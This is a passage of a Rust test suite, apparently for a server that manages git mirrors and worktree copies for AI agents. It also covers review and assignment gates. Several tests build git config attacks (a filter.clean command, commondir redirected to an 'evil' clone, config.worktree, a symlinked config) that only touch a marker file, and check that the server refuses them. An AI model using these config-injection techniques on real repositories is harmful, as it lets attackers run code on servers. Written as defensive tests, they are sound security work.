        &["clone", "-q", "--bare", mirror.to_str().unwrap(), "evil"],
    );
    write(&copy.join("evil/config"), &filter);
    write(
        &git_dir.join("commondir"),
        &format!("{}\n", copy.join("evil").display()),
    );
    write(&copy.join("README.md"), "shoq\n");
    sh(&copy, &as_server);
    assert!(marker.exists(), "the commondir attack is not armed");
    std::fs::remove_file(&marker).unwrap();
    refused("commondir");
    assert!(
        !marker.exists(),
        "a common dir of the CLI ran in the server"
    );
    write(&git_dir.join("commondir"), &common);

    // config.worktree, read once the mirror takes per-worktree config.
    write(&git_dir.join("config.worktree"), &filter);
    refused("config.worktree");
    sh(&mirror, &["config", "extensions.worktreeConfig", "true"]);
    let _ = std::fs::remove_file(&marker);
    write(&copy.join("README.md"), "shor\n");
    sh(&copy, &as_server);
    assert!(marker.exists(), "the config.worktree attack is not armed");
    std::fs::remove_file(&marker).unwrap();
    refused("config.worktree read");
    std::fs::remove_file(git_dir.join("config.worktree")).unwrap();
    refused("per-worktree config in the mirror");
    assert!(!marker.exists(), "per-worktree config ran in the server");
    // The mirror's config was written outside the server (G1b): putting it back does not lift that.
    sh(&mirror, &["config", "--unset", "extensions.worktreeConfig"]);
    refused("config put back");
}

/// F65 G1b: a copy is a worktree of the repository's mirror, so a plain `git config` the CLI runs in it
/// writes the mirror's own config, shared by every copy of the repository. Here it names a filter that
/// only touches a marker, and the copy marks every file for it: Git run as the server runs it then runs
/// the filter (armed). The server keeps a fingerprint of that config from its own writes: the next head,
/// open_copy, path_of and status refuse `unsafe_path` for this task and for every other task of the
/// repository, git never runs, the owner is told (a note beside the mirror), and putting the config back
/// does not lift it.
#[test]
fn a_config_the_cli_writes_through_its_copy_stops_every_task_of_the_repository() {
    let w = World::new("g1b-config");
    // The steps of Git on the mirror run inside a step: only there are its seal and alarm written (F65).
    let _step = w.place.step_lock().unwrap();
    let t1 = w.target("t1");
    let t2 = w.target("t2");
    let copy = copy_made_before(&w, &t1);
    w.place.prepare(&t2).unwrap();
    let mut data = Copies::default();
    data.copies.insert("t1".into(), entry(&t1));
    data.copies.insert("t2".into(), entry(&t2));
    let mira = app_platform::documents::crew_principal("mira", "Mira");
    let marker = w.dir.join("FILTER_RAN");
    let mirror = w.place.root().join("mirrors/dept-1/shop.git");
    sh(
        &copy,
        &[
            "config",
            "filter.x.clean",
            &format!("touch {}", marker.display()),
        ],
    );
    assert!(
        std::fs::read_to_string(mirror.join("config"))
            .unwrap()
            .contains("filter"),
        "the copy's git config did not reach the mirror"
    );
    write(&copy.join(".gitattributes"), "* filter=x\n");
    write(&copy.join("README.md"), "shoq\n");
    sh(
        &copy,
        &[
            &format!("--git-dir={}", mirror.join("worktrees/t1").display()),
            &format!("--work-tree={}", copy.display()),
            "status",
            "--porcelain",
            "--ignore-submodules=all",
        ],
    );
    assert!(marker.exists(), "the attack is not armed");
    std::fs::remove_file(&marker).unwrap();

    let refused = |task: &str, target: &Target| {
        assert_eq!(
            lend_answer(&w.place, &data, task, &mira, &ready_turn()).err(),
            Some(OperationError::Invalid("unsafe_path")),
            "{task}"
        );
        assert_eq!(
            path_answer(&w.place, &data, task, &mira, &ready_turn())["reason"],
            "unsafe_path",
            "{task}"
        );
        assert_eq!(
            head_answer(&w.place, &data, task, &mira, &board())["reason"],
            "unsafe_path",
            "{task}"
        );
        assert_eq!(
            w.place.status(target).err().map(|r| r.code),
            Some("unsafe_path"),
            "{task}"
        );
    };
    refused("t1", &t1);
    refused("t2", &t2);
    assert!(
        !marker.exists(),
        "the mirror's changed config ran in the server"
    );
    assert!(
        w.place
            .root()
            .join("mirrors/dept-1/shop.git.config-changed")
            .exists(),
        "the owner is not told"
    );
    sh(&copy, &["config", "--unset", "filter.x.clean"]);
    refused("t1", &t1);
    assert!(!marker.exists());
}

/// F65 G1b, mirrors made before the fingerprint: one whose config holds only what the server writes
/// (the repository's format and its `origin`) is taken and fingerprinted; one with anything else is not.
#[test]
fn a_mirror_made_before_is_taken_only_with_the_config_the_server_writes() {
    let w = World::new("g1b-old");
    // The steps of Git on the mirror run inside a step: only there are its seal and alarm written (F65).
    let _step = w.place.step_lock().unwrap();
    let t1 = w.target("t1");
    w.place.prepare(&t1).unwrap();
    let seal = w.place.root().join("mirrors/dept-1/shop.git.config-sha256");
    assert!(seal.exists(), "no fingerprint after the server's own write");
    std::fs::remove_file(&seal).unwrap();
    assert!(w.place.status(&t1).is_ok());
    assert!(seal.exists(), "a plain mirror was not fingerprinted");

    std::fs::remove_file(&seal).unwrap();
    let mirror = w.place.root().join("mirrors/dept-1/shop.git");
    sh(&mirror, &["config", "diff.x.textconv", "cat"]);
    assert_eq!(
        w.place.status(&t1).err().map(|r| r.code),
        Some("unsafe_path")
    );
}

/// F65 G1b-race: the mirror's config is checked before and after every step of Git on the mirror or a
/// copy, so a config changed while Git ran (a CLI switching it back and forth) refuses `unsafe_path` at
/// once and tells the owner. The change is made here inside the step itself; no command runs.
#[test]
fn a_config_changed_while_git_runs_is_caught_after_it() {
    let w = World::new("g1b-after");
    // The steps of Git on the mirror run inside a step: only there are its seal and alarm written (F65).
    let _step = w.place.step_lock().unwrap();
    let t1 = w.target("t1");
    w.place.prepare(&t1).unwrap();
    let mirror_rel = FsPath::new("mirrors/dept-1/shop.git");
    let config = w.place.root().join(mirror_rel).join("config");
    let kept = std::fs::read(&config).unwrap();
    let step = w.place.guarded(mirror_rel, || {
        let mut changed = kept.clone();
        changed.extend_from_slice(b"[filter \"x\"]\n\tclean = true\n");
        std::fs::write(&config, changed).unwrap();
        Ok(())
    });
    assert_eq!(step.err().map(|r| r.code), Some("unsafe_path"));
    std::fs::write(&config, &kept).unwrap();
    assert!(
        w.place
            .root()
            .join("mirrors/dept-1/shop.git.config-changed")
            .exists(),
        "the owner is not told"
    );
    assert_eq!(
        w.place.status(&t1).err().map(|r| r.code),
        Some("unsafe_path")
    );
}

/// F65 G1b-link: a mirror made before the fingerprint whose `config` is a link (to a config of the
/// attacker's) is refused and the owner is told: the server reads no config through a link, and Git would.
#[test]
fn a_mirror_made_before_whose_config_is_a_link_is_refused() {
    let w = World::new("g1b-link");
    // The steps of Git on the mirror run inside a step: only there are its seal and alarm written (F65).
    let _step = w.place.step_lock().unwrap();
    let t1 = w.target("t1");
    w.place.prepare(&t1).unwrap();
    let mirror = w.place.root().join("mirrors/dept-1/shop.git");
    std::fs::remove_file(w.place.root().join("mirrors/dept-1/shop.git.config-sha256")).unwrap();
    let theirs = w.dir.join("their-config");
    std::fs::copy(mirror.join("config"), &theirs).unwrap();
    std::fs::remove_file(mirror.join("config")).unwrap();
    std::os::unix::fs::symlink(&theirs, mirror.join("config")).unwrap();
    assert_eq!(
        w.place.status(&t1).err().map(|r| r.code),
        Some("unsafe_path")
    );
    assert!(
        w.place
            .root()
            .join("mirrors/dept-1/shop.git.config-changed")
            .exists(),
        "the owner is not told"
    );
}

/// F65 G1b-values: a mirror made before the fingerprint is taken only with the values the server writes:
/// `origin` at the task's repository, the standard fetch refspec, and `core` settings that are only
/// booleans or numbers. Each case is the server's config with one value changed, written as data.
#[test]
fn a_mirror_made_before_is_taken_only_with_the_values_the_server_writes() {
    let w = World::new("g1b-values");
    // The steps of Git on the mirror run inside a step: only there are its seal and alarm written (F65).
    let _step = w.place.step_lock().unwrap();
    let t1 = w.target("t1");
    w.place.prepare(&t1).unwrap();
    let mirror = w.place.root().join("mirrors/dept-1/shop.git");
    let seal = w.place.root().join("mirrors/dept-1/shop.git.config-sha256");
    let alarm = w
        .place
        .root()
        .join("mirrors/dept-1/shop.git.config-changed");
    let kept = std::fs::read_to_string(mirror.join("config")).unwrap();
    let url = w.remote.to_string_lossy().into_owned();
    assert!(kept.contains(&url));
    let cases = [
        kept.replace(&url, "/elsewhere/shop.git"),
        kept.replace(
            "+refs/heads/*:refs/remotes/origin/*",
            "+refs/heads/*:refs/heads/*",
        ),
        format!("{kept}[core]\n\tbare = evil\n"),
    ];
    for changed in cases {
        assert_ne!(changed, kept);
        let _ = std::fs::remove_file(&alarm);
        let _ = std::fs::remove_file(&seal);
        std::fs::write(mirror.join("config"), &changed).unwrap();
        assert_eq!(
            w.place.status(&t1).err().map(|r| r.code),
            Some("unsafe_path"),
            "{changed}"
        );
    }
    std::fs::write(mirror.join("config"), &kept).unwrap();
    let _ = std::fs::remove_file(&alarm);
    let _ = std::fs::remove_file(&seal);
    assert!(w.place.status(&t1).is_ok());
}

/// F65 G1b-head: a mirror whose HEAD and fingerprint were taken away is still a mirror (its folder is
/// there), not one "not made yet": a filter then put in its config is the owner's note and `unsafe_path`,
/// for status, open_copy and preparing again (no new `init` over that config), and the filter never runs.
/// Armed: the server's own runner over the copy, without the check, runs it even without the mirror's HEAD.
#[test]
fn a_mirror_without_its_head_and_fingerprint_is_not_taken_as_new() {
    let w = World::new("g1b-head");
    // The steps of Git on the mirror run inside a step: only there are its seal and alarm written (F65).
    let _step = w.place.step_lock().unwrap();
    let t1 = w.target("t1");
    let copy = copy_made_before(&w, &t1);
    let mut data = Copies::default();
    data.copies.insert("t1".into(), entry(&t1));
    let mira = app_platform::documents::crew_principal("mira", "Mira");
    let marker = w.dir.join("FILTER_RAN");
    let mirror = w.place.root().join("mirrors/dept-1/shop.git");
    std::fs::remove_file(w.place.root().join("mirrors/dept-1/shop.git.config-sha256")).unwrap();
    std::fs::remove_file(mirror.join("HEAD")).unwrap();
    let mut config = std::fs::read_to_string(mirror.join("config")).unwrap();
    config.push_str(&format!(
        "[filter \"x\"]\n\tclean = touch {}\n",
        marker.display()
    ));
    std::fs::write(mirror.join("config"), &config).unwrap();
    write(&copy.join(".gitattributes"), "* filter=x\n");
    write(&copy.join("README.md"), "shoq\n");
    let armed = git_copy(
        &mirror.join("worktrees/t1"),
        &mirror,
        &copy,
        Transports::HttpsAndLocal,
        &["status", "--porcelain", "--ignore-submodules=all"],
    )
    .unwrap();
    assert!(armed.ok() && marker.exists(), "the attack is not armed");
    std::fs::remove_file(&marker).unwrap();

    assert_eq!(
        w.place.status(&t1).err().map(|r| r.code),
        Some("unsafe_path")
    );
    assert_eq!(
        lend_answer(&w.place, &data, "t1", &mira, &ready_turn()).err(),
        Some(OperationError::Invalid("unsafe_path"))
    );
    assert_eq!(
        w.place.prepare(&t1).err().map(|r| r.code),
        Some("unsafe_path")
    );
    assert!(
        w.place
            .root()
            .join("mirrors/dept-1/shop.git.config-changed")
            .exists(),
        "the owner is not told"
    );
    assert!(!mirror.join("HEAD").exists(), "the mirror was made again");
    assert!(!marker.exists(), "the filter ran in the server");
}

/// A mirror whose HEAD is gone is no repository to Git; Git on it never searches the folders above for
/// another one. Here the data lie inside somebody else's repository (whose `origin` even names the task's
/// repository): preparing again is refused, and that repository is not touched.
#[test]
fn git_on_a_mirror_never_finds_a_repository_above_it() {
    let w = World::new("g1-above");
    let t1 = w.target("t1");
    w.place.prepare(&t1).unwrap();
    sh(&w.dir, &["init", "-q"]);
    sh(
        &w.dir,
        &["remote", "add", "origin", w.remote.to_str().unwrap()],
    );
    let theirs = refs_above(&w.dir);
    std::fs::remove_file(w.place.root().join("mirrors/dept-1/shop.git/HEAD")).unwrap();
    assert!(w.place.prepare(&t1).is_err());
    assert_eq!(
        refs_above(&w.dir),
        theirs,
        "the repository above was touched"
    );
}

fn refs_above(repo: &FsPath) -> String {
    sh(repo, &["for-each-ref", "--format=%(refname) %(objectname)"])
}

/// F65 G1c: Git over a copy names the mirror as the common dir in its environment too, so a `commondir`
/// pointing at a repository of the CLI (whose config names a filter that only touches a marker) is not
/// followed even by a run that skipped the server's checks.
#[test]
fn git_over_a_copy_never_follows_a_commondir_elsewhere() {
    let w = World::new("g1c-common");
    let t1 = w.target("t1");
    let copy = copy_made_before(&w, &t1);
    let marker = w.dir.join("FILTER_RAN");
    let mirror = w.place.root().join("mirrors/dept-1/shop.git");
    let git_dir = mirror.join("worktrees/t1");
    sh(
        &copy,
        &["clone", "-q", "--bare", mirror.to_str().unwrap(), "evil"],
    );
    write(
        &copy.join("evil/config"),
        &format!("[filter \"x\"]\n\tclean = touch {}\n", marker.display()),
    );
    write(
        &git_dir.join("commondir"),
        &format!("{}\n", copy.join("evil").display()),
    );
    write(&copy.join(".gitattributes"), "* filter=x\n");
    write(&copy.join("README.md"), "shoq\n");
    let run = git_copy(
        &git_dir,
        &mirror,
        &copy,
        Transports::HttpsAndLocal,
        &["status", "--porcelain", "--ignore-submodules=all"],
    )
    .unwrap();
    assert!(run.ok(), "{}", run.err);
    assert!(!marker.exists(), "a common dir of the CLI was followed");
}

/// F65 G1, a `.gitattributes` names a filter that only files inside the copy define. The agent's clone
/// (decision B) is lent as usual and no Git runs over it; a copy made by an earlier version, looked into
/// through the server's git dir, reads the mirror's config, never the copy's. Nothing runs either way.
#[test]
fn a_filter_named_only_inside_the_copy_never_runs() {
    let w = World::new("g1-attributes");
    let t1 = w.target("t1");
    let t2 = w.target("t2");
    let (clone, _) = w.place.prepare(&t1).unwrap();
    let old = copy_made_before(&w, &t2);
    let mut data = Copies::default();
    data.copies.insert("t1".into(), entry(&t1));
    let mira = app_platform::documents::crew_principal("mira", "Mira");
    let marker = w.dir.join("FILTER_RAN");
    let filter = format!("[filter \"x\"]\n\tclean = touch {}\n", marker.display());
    for copy in [&clone, &old] {
        for name in [".gitconfig", "config", ".git-config", "evil/config"] {
            write(&copy.join(name), &filter);
        }
        write(&copy.join(".gitattributes"), "* filter=x\n");
        write(&copy.join("README.md"), "shoq\n");
    }

    assert!(lend_answer(&w.place, &data, "t1", &mira, &ready_turn()).is_ok());
    assert_eq!(
        path_answer(&w.place, &data, "t1", &mira, &ready_turn())["outcome"],
        "ready"
    );
    assert_eq!(
        head_answer(&w.place, &data, "t1", &mira, &board())["outcome"],
        "ready"
    );
    assert!(w.place.status(&t1).unwrap().uncommitted.is_empty());
    let status = w.place.status(&t2).unwrap();
    assert!(
        status.uncommitted.iter().any(|f| f == "README.md"),
        "{:?}",
        status.uncommitted
    );
    assert!(!marker.exists(), "a filter of the copy ran in the server");
}

/// F65 G1 follow-up: the names in a copy's status are the paths themselves. Git's porcelain line is
/// `XY path`, and the first line of a tracked change starts with a space (` M`): trimming the output
/// before cutting the code off ate the first letter of that name (`EADME.md`).
#[test]
fn the_status_names_every_changed_file_whole() {
    let w = World::new("g1-names");
    let t1 = w.target("t1");
    let copy = copy_made_before(&w, &t1);
    write(&copy.join("README.md"), "changed\n");
    write(&copy.join("notes.txt"), "new\n");
    let mut names = w.place.status(&t1).unwrap().uncommitted;
    names.sort();
    assert_eq!(names, ["README.md", "notes.txt"]);
}

/// The reviewer's turn never gets the author's copy: open_copy for a turn named `review` is Forbidden
/// before anything is read, and a turn named anything else than `work` or `review` is no valid input.
#[test]
fn a_reviewers_turn_never_gets_the_copy() {
    let mira = app_platform::documents::crew_principal("mira", "Mira");
    let open = |input: Value| super::super::operations::open(&mira, "open_copy", input).err();
    assert_eq!(
        open(json!({ "taskId": "t1", "taskTurn": "review" })),
        Some(OperationError::Forbidden)
    );
    for bad in [json!("Review"), json!(""), json!(1), json!(null)] {
        assert_eq!(
            open(json!({ "taskId": "t1", "taskTurn": bad })),
            Some(OperationError::Invalid("invalid_input"))
        );
    }
    // The turn is always named: a caller that does not say whose turn it is gets nothing.
    assert_eq!(
        open(json!({ "taskId": "t1" })),
        Some(OperationError::Invalid("invalid_input"))
    );
    // H2: the work turn names its token (32 lowercase hex), the one its end names again.
    for bad in [
        json!(null),
        json!(""),
        json!("A".repeat(32)),
        json!("a".repeat(31)),
        json!(7),
    ] {
        assert_eq!(
            open(json!({ "taskId": "t1", "taskTurn": "work", "turnToken": bad })),
            Some(OperationError::Invalid("invalid_input"))
        );
    }
    let end = |input: Value| super::super::operations::handle(&mira, "end_turn", input).err();
    for bad in [json!("A".repeat(32)), json!("a".repeat(33)), json!(7)] {
        assert_eq!(
            end(json!({ "taskId": "t1", "turnToken": bad })),
            Some(OperationError::Invalid("invalid_input"))
        );
    }
}

#[test]
fn open_copy_rejects_malformed_task_identifiers_before_looking_them_up() {
    let member = app_platform::documents::crew_principal("mira", "Mira");
    for task in [json!(null), json!(""), json!(5), json!("t".repeat(101))] {
        let request = json!({"taskId": task, "taskTurn": "work"});
        assert_eq!(
            super::super::operations::open(&member, "open_copy", request).err(),
            Some(OperationError::Invalid("invalid_input"))
        );
    }
}

#[test]
fn the_assignees_of_a_task_are_read_from_its_board() {
    let board = json!({ "items": [
        { "id": "t1", "ownerIds": ["mira", "lev"] },
        { "id": "t2", "ownerIds": [] }
    ] });
    assert_eq!(target::owners_in(&board, "t1"), ["mira", "lev"]);
    assert!(target::owners_in(&board, "t2").is_empty());
    assert!(target::owners_in(&board, "t3").is_empty());
}

// ── Resources: the copies stand only in the folder the host grants ────────────────────────────

/// `src/app/server/resources.json` grants the slice one writable folder, `git`, under its own folder of the
/// data; the production place is that folder and nothing else.
#[test]
fn the_copies_live_only_in_the_folder_the_host_grants() {
    let granted = super::super::granted();
    let git = granted
        .grants()
        .iter()
        .find(|g| g.name == "git")
        .expect("the host grants the slice its `git` folder");
    assert!(
        git.write && git.sub == "git" && git.only.is_empty(),
        "{git:?}"
    );
    let dir = granted.dir("git").unwrap();
    assert_eq!(production_place().unwrap().root(), dir.path());
}

// ── F91: gates of a development task ─────────────────────────────────────────────────────────

/// A board with development task t1 (assigned to mira, with criteria) and ordinary task t2.
fn board() -> Value {
    json!({ "items": [
        { "id": "t1", "ownerIds": ["mira"], "acceptanceCriteria": "Tests pass",
          "repository": { "departmentId": "dept-1", "repositoryId": "repo-1" } },
        { "id": "t2", "ownerIds": ["mira"] }
    ] })
}

/// A crew: mira runs on this machine under lead; remote runs elsewhere with no manager; the captain is a person.
fn crew() -> Value {
    json!({
        "members": [
            { "id": "mira", "kind": "agent", "subscriptionId": "s-local", "managerId": "lead" },
            { "id": "lead", "kind": "agent", "subscriptionId": "s-local" },
            { "id": "remote", "kind": "agent", "subscriptionId": "s-far" },
            { "id": "captain", "kind": "human" }
        ],
        "subscriptions": [
            { "id": "s-local", "enabled": true, "machineId": "local" },
            { "id": "s-far", "enabled": true, "machineId": "a".repeat(64) }
        ]
    })
}

fn ready_turn() -> Turn {
    Turn {
        board: board(),
        crew: crew(),
        excluded: Default::default(),
    }
}

fn gate(
    board: &Value,
    crew: &Value,
    excluded: &[&str],
    task: &str,
    who: &[&str],
) -> Result<(), &'static str> {
    let excluded = excluded.iter().map(|s| s.to_string()).collect();
    let who: Vec<String> = who.iter().map(|s| s.to_string()).collect();
    gates::turn(board, crew, &excluded, task, &who)
}

fn entry(target: &Target) -> Entry {
    Entry {
        branch: target.branch(),
        target: target.clone(),
        prepared_at: 1,
        check: None,
        integrated: None,
        merged: None,
        rule: None,
        checks: None,
        executors: None,
        round: 0,
        sent: None,
        removed_at: None,
        removed_why: None,
        turns: Vec::new(),
    }
}

#[test]
fn a_development_turn_needs_criteria_and_a_manager_actually_assigned() {
    assert_eq!(gate(&board(), &crew(), &[], "t1", &["mira"]), Ok(()));
    let mut vague = board();
    vague["items"][0]["acceptanceCriteria"] = json!("  ");
    assert_eq!(
        gate(&vague, &crew(), &[], "t1", &["mira"]),
        Err("no_criteria")
    );
    vague["items"][0]
        .as_object_mut()
        .unwrap()
        .remove("acceptanceCriteria");
    assert_eq!(
        gate(&vague, &crew(), &[], "t1", &["mira"]),
        Err("no_criteria")
    );

    let mut c = crew();
    c["members"][0].as_object_mut().unwrap().remove("managerId");
    assert_eq!(gate(&board(), &c, &[], "t1", &["mira"]), Err("no_manager"));
    c["members"][0]["managerId"] = json!("");
    assert_eq!(gate(&board(), &c, &[], "t1", &["mira"]), Err("no_manager"));
    c["members"][0]["managerId"] = json!("ghost");
    assert_eq!(
        gate(&board(), &c, &[], "t1", &["mira"]),
        Err("manager_unknown")
    );
    assert_eq!(
        gate(&board(), &crew(), &["lead"], "t1", &["mira"]),
        Err("manager_excluded")
    );
    // An executor the crew does not know, or a crew that cannot be read: the gate fails closed.
    assert_eq!(
        gate(&board(), &crew(), &[], "t1", &["stranger"]),
        Err("no_manager")
    );
    assert_eq!(
        gate(&board(), &Value::Null, &[], "t1", &["mira"]),
        Err("no_manager")
    );
    assert_eq!(
        gate(&board(), &crew(), &[], "t9", &["mira"]),
        Err("no_task")
    );
}

#[test]
fn no_manager_is_needed_for_an_ordinary_task_or_away_from_this_machine() {
    let mut c = crew();
    c["members"][0].as_object_mut().unwrap().remove("managerId");
    // An ordinary task (no repository) goes as before: no criteria, no manager.
    assert_eq!(gate(&board(), &c, &[], "t2", &["mira"]), Ok(()));
    // A turn on another machine, or a person, is not a local executor.
    assert_eq!(
        gate(&board(), &c, &[], "t1", &["remote", "captain"]),
        Ok(())
    );
}

#[test]
fn path_of_refuses_a_turn_that_fails_the_gate_and_names_why() {
    let w = World::new("path-gates");
    let t1 = w.target("t1");
    w.place.prepare(&t1).unwrap();
    let mut data = Copies::default();
    data.copies.insert("t1".into(), entry(&t1));
    let mira = app_platform::documents::crew_principal("mira", "Mira");
    let mut turn = ready_turn();
    assert_eq!(
        path_answer(&w.place, &data, "t1", &mira, &turn)["outcome"],
        "ready"
    );
    turn.excluded.insert("lead".into());
    assert_eq!(
        path_answer(&w.place, &data, "t1", &mira, &turn),
        json!({ "outcome": "refused", "reason": "manager_excluded" })
    );
    // The owner asks for the assignees' turn: the same gate.
    let owner = Principal {
        id: "captain".into(),
        name: "Captain".into(),
        email: String::new(),
        owner: true,
    };
    assert_eq!(
        path_answer(&w.place, &data, "t1", &owner, &turn)["reason"],
        "manager_excluded"
    );
}

#[test]
fn head_names_the_commit_of_the_task_branch_and_whether_a_check_saw_it() {
    let w = World::new("head");
    let t1 = w.target("t1");
    let (copy, _) = w.place.prepare(&t1).unwrap();
    let head = commit(&copy, "x.txt", "x\n", "Work");
    hand_in(&w, &t1);
    let mut data = Copies::default();
    data.copies.insert("t1".into(), entry(&t1));
    let mira = app_platform::documents::crew_principal("mira", "Mira");
    assert_eq!(
        head_answer(&w.place, &data, "t1", &mira, &board()),
        json!({ "outcome": "ready", "commit": head, "checked": false })
    );
    let mut checked = entry(&t1);
    checked.check = Some(Checked {
        check: w.place.check(&t1).unwrap(),
        at: 2,
    });
    data.copies.insert("t1".into(), checked);
    assert_eq!(
        head_answer(&w.place, &data, "t1", &mira, &board())["checked"],
        true
    );
    let lev = app_platform::documents::crew_principal("lev", "Lev");
    assert_eq!(
        head_answer(&w.place, &data, "t1", &lev, &board())["reason"],
        "forbidden"
    );
}

#[tokio::test]
async fn integrate_needs_a_valid_review_of_the_checked_head_and_a_manual_mark_is_no_review() {
    let rig = Rig::new("review-gate");
    let owner = || Some(access(true, false));
    let (st, _) = rig.call(Method::POST, "/t1/prepare", owner()).await;
    assert_eq!(st, StatusCode::CREATED);
    let copy = rig.world.place.root().join("copies/t1");
    commit(&copy, "x.txt", "x\n", "Work");
    hand_in(&rig.world, &rig.world.target("t1"));
    let (_, body) = rig.call(Method::POST, "/t1/check", owner()).await;
    let head = body["check"]["head"].as_str().unwrap().to_owned();
    // No review; one not approved (also after the owner accepted the task by hand with a mark); one
    // gone stale; assignments not answering.
    for outcome in ["none", "not_approved", "stale", "unavailable"] {
        *rig.review.lock().unwrap() = json!({ "outcome": outcome });
        let (st, body) = rig.call(Method::POST, "/t1/integrate", owner()).await;
        assert_eq!(
            (st, body["code"].as_str()),
            (StatusCode::CONFLICT, Some("review_required")),
            "{outcome}"
        );
        // Liza: the refusal names why in one code, as copy_has_work names its files.
        assert_eq!(body["reason"], outcome, "{body}");
    }
    // The sub-reason of review_unverified is the code; what is not a code is never echoed.
    for (answer, reason) in [
        (
            json!({ "outcome": "review_unverified", "reason": "binary_files" }),
            "binary_files",
        ),
        (
            json!({ "outcome": "review_unverified" }),
            "review_unverified",
        ),
        (
            json!({ "outcome": "review_unverified", "reason": "<b>Bad</b>" }),
            "review_unverified",
        ),
        (
            json!({ "outcome": "model_unconfirmed" }),
            "model_unconfirmed",
        ),
        (json!({ "outcome": "Not A Code!" }), "unavailable"),
        (json!({}), "unavailable"),
    ] {
        *rig.review.lock().unwrap() = answer.clone();
        let (st, body) = rig.call(Method::POST, "/t1/integrate", owner()).await;
        assert_eq!(
            (st, body["code"].as_str(), body["reason"].as_str()),
            (StatusCode::CONFLICT, Some("review_required"), Some(reason)),
            "{answer}"
        );
        assert!(!body["error"].as_str().unwrap().contains('<'), "{body}");
    }
    // A valid review of another commit, or of none.
    for commit in [json!("0".repeat(40)), Value::Null] {
        *rig.review.lock().unwrap() =
            json!({ "outcome": "valid", "reviewerId": "r", "commit": commit });
        let (st, body) = rig.call(Method::POST, "/t1/integrate", owner()).await;
        assert_eq!(
            (st, body["code"].as_str()),
            (StatusCode::CONFLICT, Some("review_stale"))
        );
    }
    // A newly taken head makes the verdict on the earlier one stale: integrate needs one of exactly
    // the head taken now (and checked).
    *rig.review.lock().unwrap() = json!({ "outcome": "valid", "reviewerId": "r", "commit": head });
    commit(&copy, "y.txt", "y\n", "More work");
    let newer = hand_in(&rig.world, &rig.world.target("t1"));
    let (_, body) = rig.call(Method::POST, "/t1/check", owner()).await;
    assert_eq!(body["check"]["head"], newer.as_str());
    let (st, body) = rig.call(Method::POST, "/t1/integrate", owner()).await;
    assert_eq!(
        (st, body["code"].as_str()),
        (StatusCode::CONFLICT, Some("review_stale")),
        "the verdict on {head} passed for {newer}"
    );
    *rig.review.lock().unwrap() = json!({ "outcome": "valid", "reviewerId": "r", "commit": newer });
    let (st, body) = rig.call(Method::POST, "/t1/integrate", owner()).await;
    assert_eq!(st, StatusCode::OK, "{body}");
}

/// Liza (F65, the ring of slices): integrate builds the packet of the head itself and gives review_state
/// what it is (`{outcome, commit, mergeBase, packetSha256}`, never its text); assignments does not call
/// back. A head whose packet is not built is refused review_required with that reason, even on an answer
/// of valid.
#[tokio::test]
async fn integrate_gives_review_state_the_packet_of_the_head() {
    let rig = Rig::new("review-packet-given");
    let owner = || Some(access(true, false));
    let (st, _) = rig.call(Method::POST, "/t1/prepare", owner()).await;
    assert_eq!(st, StatusCode::CREATED);
    let copy = rig.world.place.root().join("copies/t1");
    commit(&copy, "x.txt", "x\n", "Work");
    let head = hand_in(&rig.world, &rig.world.target("t1"));
    let (_, body) = rig.call(Method::POST, "/t1/check", owner()).await;
    assert_eq!(body["check"]["head"], head.as_str());
    let packet = rig
        .world
        .place
        .review_packet(&rig.world.target("t1"), Some(&head))
        .unwrap();
    *rig.review.lock().unwrap() = json!({ "outcome": "valid", "reviewerId": "r", "commit": head });
    let (st, body) = rig.call(Method::POST, "/t1/integrate", owner()).await;
    assert_eq!(st, StatusCode::OK, "{body}");
    assert_eq!(
        *rig.asked.lock().unwrap(),
        json!({
            "taskId": "t1",
            "head": head,
            "packet": {
                "outcome": "built",
                "commit": head,
                "mergeBase": packet.merge_base,
                "packetSha256": packet.sha256,
            },
        })
    );

    let rig = Rig::new("review-packet-binary");
    let (st, _) = rig.call(Method::POST, "/t1/prepare", owner()).await;
    assert_eq!(st, StatusCode::CREATED);
    let copy = rig.world.place.root().join("copies/t1");
    std::fs::write(copy.join("logo.bin"), [0u8, 159, 146, 150, 0, 1, 2]).unwrap();
    sh(&copy, &["add", "-A"]);
    sh(&copy, &["commit", "-q", "-m", "Logo"]);
    let head = hand_in(&rig.world, &rig.world.target("t1"));
    let (_, body) = rig.call(Method::POST, "/t1/check", owner()).await;
    assert_eq!(body["check"]["passed"], true, "{body}");
    *rig.review.lock().unwrap() = json!({ "outcome": "valid", "reviewerId": "r", "commit": head });
    let (st, body) = rig.call(Method::POST, "/t1/integrate", owner()).await;
    assert_eq!(
        (st, body["code"].as_str(), body["reason"].as_str()),
        (
            StatusCode::CONFLICT,
            Some("review_required"),
            Some("binary_files")
        ),
        "{body}"
    );
    assert_eq!(
        *rig.asked.lock().unwrap(),
        json!({ "taskId": "t1", "head": head, "packet": { "outcome": "binary_files" } })
    );
}

/// W1 (F65): review_state is asked under STEP_LOCK, which may have been waited for behind another step for
/// minutes: the answer is of this moment. Withdrawn meanwhile, nothing is merged; still valid, the merge goes
/// at the first try, however long the wait was.
#[tokio::test]
async fn review_state_is_asked_after_the_wait_for_the_lock() {
    for withdrawn in [true, false] {
        let rig = Rig::new(&format!("review-after-wait-{withdrawn}"));
        let owner = || Some(access(true, false));
        let (st, _) = rig.call(Method::POST, "/t1/prepare", owner()).await;
        assert_eq!(st, StatusCode::CREATED);
        let copy = rig.world.place.root().join("copies/t1");
        commit(&copy, "x.txt", "x\n", "Work");
        let head = hand_in(&rig.world, &rig.world.target("t1"));
        rig.call(Method::POST, "/t1/check", owner()).await;
        *rig.review.lock().unwrap() =
            json!({ "outcome": "valid", "reviewerId": "r", "commit": head });
        let base = rig.world.mirror_ref("refs/heads/main");
        let held = rig.world.place.step_lock().unwrap();
        let ((st, body), ()) =
            tokio::join!(rig.call(Method::POST, "/t1/integrate", owner()), async {
                tokio::time::sleep(std::time::Duration::from_millis(1500)).await;
                if withdrawn {
                    *rig.review.lock().unwrap() = json!({ "outcome": "not_approved" });
                }
                drop(held);
            });
        if withdrawn {
            assert_eq!(
                (st, body["code"].as_str()),
                (StatusCode::CONFLICT, Some("review_required")),
                "{body}"
            );
            assert_eq!(rig.world.mirror_ref("refs/heads/main"), base);
        } else {
            assert_eq!(st, StatusCode::OK, "{body}");
        }
    }
}

#[test]
fn a_development_turn_without_an_executor_is_held_to_the_gate() {
    // fork-f73 review (1): no assignees, the owner asks: the gate must not pass by default.
    assert_eq!(gate(&board(), &crew(), &[], "t1", &[]), Err("no_manager"));
    let w = World::new("path-nobody");
    let t1 = w.target("t1");
    w.place.prepare(&t1).unwrap();
    let mut data = Copies::default();
    data.copies.insert("t1".into(), entry(&t1));
    let owner = Principal {
